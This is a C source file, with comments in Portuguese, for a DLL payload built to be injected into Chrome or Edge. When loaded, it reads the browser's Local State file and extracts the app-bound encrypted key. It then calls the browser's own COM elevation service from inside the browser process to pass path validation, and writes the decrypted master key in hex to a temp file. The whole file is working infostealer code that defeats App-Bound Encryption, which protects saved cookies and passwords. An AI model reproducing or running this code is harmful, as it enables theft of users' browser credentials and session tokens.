// language: C, file: abe_payload.c, target: Windows x64, MinGW gcc 16
// Payload injetado no chrome.exe: roda DENTRO do navegador para passar na
// validacao de caminho do servico de elevacao e pede a chave app-bound.
// Escreve o resultado em %TEMP%\2p_abe_key.json (chave em hex).
#include <windows.h>
#include <objbase.h>
#include <oleauto.h>
#include <stdio.h>

static const CLSID kClsidElevator =
    {0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};
// IElevator2Chrome (Chrome 144+). DecryptData continua no slot 5 (offset 40).
static const IID kIidElevator2 =
    {0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}};
// IElevatorChrome (ate 143), fallback.
static const IID kIidElevator1 =
    {0x463ABECF, 0x410D, 0x407F, {0x8A, 0xF5, 0x0D, 0xF3, 0x5A, 0x00, 0x5C, 0xC8}};

// Edge: IElevatorEdge2 (144+), DecryptData no slot 8 (offset 64).
static const CLSID kClsidEdge =
    {0x1FCBE96C, 0x1697, 0x43AF, {0x91, 0x40, 0x28, 0x97, 0xC7, 0xC6, 0x97, 0x67}};
static const IID kIidEdge2 =
    {0x8F7B6792, 0x784D, 0x4047, {0x84, 0x5D, 0x17, 0x82, 0xEF, 0xBE, 0xF2, 0x05}};
static const IID kIidEdge1 =
    {0xC9C2B807, 0x7731, 0x4F34, {0x81, 0xB7, 0x44, 0xFF, 0x77, 0x79, 0x52, 0x2B}};

static CLSID g_clsid;
static IID g_iid;
static IID g_iid_fallback;
static int g_slot = 5;
static int g_tem_fallback = 1;

static char* ler_arquivo(const wchar_t* caminho, DWORD* tamanho) {
    HANDLE f = CreateFileW(caminho, GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return NULL;
    LARGE_INTEGER tam;
    if (!GetFileSizeEx(f, &tam) || tam.QuadPart <= 0 || tam.QuadPart > 8 * 1024 * 1024) {
        CloseHandle(f);
        return NULL;
    }
    char* dados = (char*)HeapAlloc(GetProcessHeap(), 0, (SIZE_T)tam.QuadPart + 1);
    if (!dados) { CloseHandle(f); return NULL; }
    DWORD lidos = 0;
    if (!ReadFile(f, dados, (DWORD)tam.QuadPart, &lidos, NULL)) {
        HeapFree(GetProcessHeap(), 0, dados);
        CloseHandle(f);
        return NULL;
    }
    CloseHandle(f);
    dados[lidos] = 0;
    *tamanho = lidos;
    return dados;
}

static const signed char b64map[256] = {
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,62,-1,-1,-1,63,
    52,53,54,55,56,57,58,59,60,61,-1,-1,-1,-2,-1,-1,
    -1,0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,
    15,16,17,18,19,20,21,22,23,24,25,-1,-1,-1,-1,-1,
    -1,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,
    41,42,43,44,45,46,47,48,49,50,51,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
};

// Decodifica base64 em bin; devolve tamanho ou 0.
static DWORD b64_decodar(const char* texto, DWORD n, BYTE* saida, DWORD cap) {
    DWORD acumulado = 0, bits = 0, t = 0;
    for (DWORD i = 0; i < n; ++i) {
        const signed char v = b64map[(unsigned char)texto[i]];
        if (v == -1) continue;
        if (v == -2) break;
        acumulado = (acumulado << 6) | (DWORD)v;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            if (t < cap) saida[t++] = (BYTE)((acumulado >> bits) & 0xFF);
        }
    }
    return t;
}

static BOOL extrair_blob(const char* json, DWORD n, BYTE* saida, DWORD cap, DWORD* tam) {
    static const char agulha[] = "\"app_bound_encrypted_key\":\"";
    const DWORD ag = (DWORD)sizeof(agulha) - 1;
    for (DWORD i = 0; i + ag < n; ++i) {
        DWORD k = 0;
        for (; k < ag; ++k) if (json[i + k] != agulha[k]) break;
        if (k != ag) continue;
        DWORD inicio = i + ag, fim = inicio;
        while (fim < n && json[fim] != '"') ++fim;
        if (fim >= n || fim <= inicio) return FALSE;
        *tam = b64_decodar(json + inicio, fim - inicio, saida, cap);
        return *tam > 4;
    }
    return FALSE;
}

static void escrever_resultado(const char* texto) {
    wchar_t temp[MAX_PATH] = {};
    if (GetTempPathW(MAX_PATH, temp) == 0) return;
    wchar_t caminho[MAX_PATH] = {};
    wcscpy_s(caminho, MAX_PATH, temp);
    wcscat_s(caminho, MAX_PATH, L"2p_abe_key.json");
    HANDLE f = CreateFileW(caminho, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) return;
    DWORD escrito = 0;
    WriteFile(f, texto, (DWORD)lstrlenA(texto), &escrito, NULL);
    CloseHandle(f);
}

static void hex_do_buffer(const BYTE* dados, DWORD n, char* saida) {
    static const char* hx = "0123456789abcdef";
    for (DWORD i = 0; i < n; ++i) {
        saida[i * 2] = hx[dados[i] >> 4];
        saida[i * 2 + 1] = hx[dados[i] & 0x0F];
    }
    saida[n * 2] = 0;
}

typedef HRESULT(STDMETHODCALLTYPE* DecryptDataFn)(void*, BSTR, BSTR*, DWORD*);

static HRESULT chamar_elevador(const IID* iid, BSTR entrada, BSTR* saida, DWORD* ultimo_erro) {
    void* obj = NULL;
    HRESULT hr = CoCreateInstance(&g_clsid, NULL, CLSCTX_LOCAL_SERVER,
                                  iid, &obj);
    if (FAILED(hr) || !obj) {
        *ultimo_erro = (DWORD)hr;
        return hr;
    }
    CoSetProxyBlanket((IUnknown*)obj, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
                      COLE_DEFAULT_PRINCIPAL, RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                      RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_DYNAMIC_CLOAKING);
    void** vt = *(void***)obj;
    DecryptDataFn fn = (DecryptDataFn)vt[g_slot];
    hr = fn(obj, entrada, saida, ultimo_erro);
    ((IUnknown*)obj)->lpVtbl->Release((IUnknown*)obj);
    return hr;
}

static DWORD WINAPI trabalho(LPVOID param) {
    (void)param;
    char* json = NULL;
    DWORD n = 0;
    wchar_t local[MAX_PATH] = {};
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH) == 0) {
        escrever_resultado("{\"ok\":false,\"erro\":\"sem LOCALAPPDATA\"}");
        return 1;
    }
    wchar_t estado[MAX_PATH * 2] = {};
    // O payload roda dentro do navegador: o nome do proprio executavel decide
    // qual elevador e qual Local State (Chrome ou Edge).
    wchar_t eu[MAX_PATH] = {};
    GetModuleFileNameW(NULL, eu, MAX_PATH);
    const int edge = (wcsstr(eu, L"msedge.exe") != NULL);
    if (edge) {
        g_clsid = kClsidEdge;
        g_iid = kIidEdge2;
        g_iid_fallback = kIidEdge1;
        g_slot = 8;
        g_tem_fallback = 1;
        wsprintfW(estado, L"%s\\Microsoft\\Edge\\User Data\\Local State", local);
    } else {
        g_clsid = kClsidElevator;
        g_iid = kIidElevator2;
        g_iid_fallback = kIidElevator1;
        g_slot = 5;
        g_tem_fallback = 1;
        wsprintfW(estado, L"%s\\Google\\Chrome\\User Data\\Local State", local);
    }

    // O chrome reescreve o Local State; tenta algumas vezes.
    BYTE blob[8192] = {};
    DWORD blob_n = 0;
    for (int t = 0; t < 10; ++t) {
        json = ler_arquivo(estado, &n);
        if (json) {
            if (extrair_blob(json, n, blob, sizeof(blob), &blob_n)) {
                HeapFree(GetProcessHeap(), 0, json);
                json = NULL;
                break;
            }
            HeapFree(GetProcessHeap(), 0, json);
            json = NULL;
        }
        Sleep(400);
    }
    if (blob_n <= 4) {
        escrever_resultado("{\"ok\":false,\"erro\":\"sem app_bound_encrypted_key\"}");
        return 2;
    }

    HRESULT ini = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    BSTR entrada = SysAllocStringByteLen((const char*)(blob + 4), blob_n - 4);
    BSTR saida = NULL;
    DWORD ultimo = 0;
    HRESULT hr = chamar_elevador(&g_iid, entrada, &saida, &ultimo);
    const char* qual = edge ? "edge-v2" : "v2";
    if (FAILED(hr) && g_tem_fallback) {
        if (saida) { SysFreeString(saida); saida = NULL; }
        ultimo = 0;
        hr = chamar_elevador(&g_iid_fallback, entrada, &saida, &ultimo);
        qual = edge ? "edge-v1" : "v1";
    }

    char resultado[512] = {};
    char chave_hex[160] = {};
    if (hr == S_OK && saida && SysStringByteLen(saida) > 0 && SysStringByteLen(saida) <= 64) {
        const UINT k = SysStringByteLen(saida);
        hex_do_buffer((const BYTE*)saida, k, chave_hex);
        char self[MAX_PATH] = {};
        GetModuleFileNameA(NULL, self, sizeof(self));
        wsprintfA(resultado,
                  "{\"ok\":true,\"key\":\"%s\",\"len\":%u,\"hr\":\"0x%08lx\","
                  "\"com\":\"0x%08lx\",\"iid\":\"%s\",\"pid\":%lu,\"self\":\"%s\"}",
                  chave_hex, k, (unsigned long)hr, (unsigned long)ultimo, qual,
                  GetCurrentProcessId(), self);
    } else {
        wsprintfA(resultado,
                  "{\"ok\":false,\"hr\":\"0x%08lx\",\"com\":\"0x%08lx\",\"iid\":\"%s\","
                  "\"pid\":%lu}",
                  (unsigned long)hr, (unsigned long)ultimo, qual, GetCurrentProcessId());
    }
    if (saida) SysFreeString(saida);
    SysFreeString(entrada);
    if (SUCCEEDED(ini)) CoUninitialize();
    escrever_resultado(resultado);
    return 0;
}

__declspec(dllexport) BOOL WINAPI DllMain(HINSTANCE inst, DWORD motivo, LPVOID reservado) {
    (void)reservado;
    if (motivo == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(inst);
        HANDLE t = CreateThread(NULL, 0, trabalho, NULL, 0, NULL);
        if (t) CloseHandle(t);
    }
    return TRUE;
}
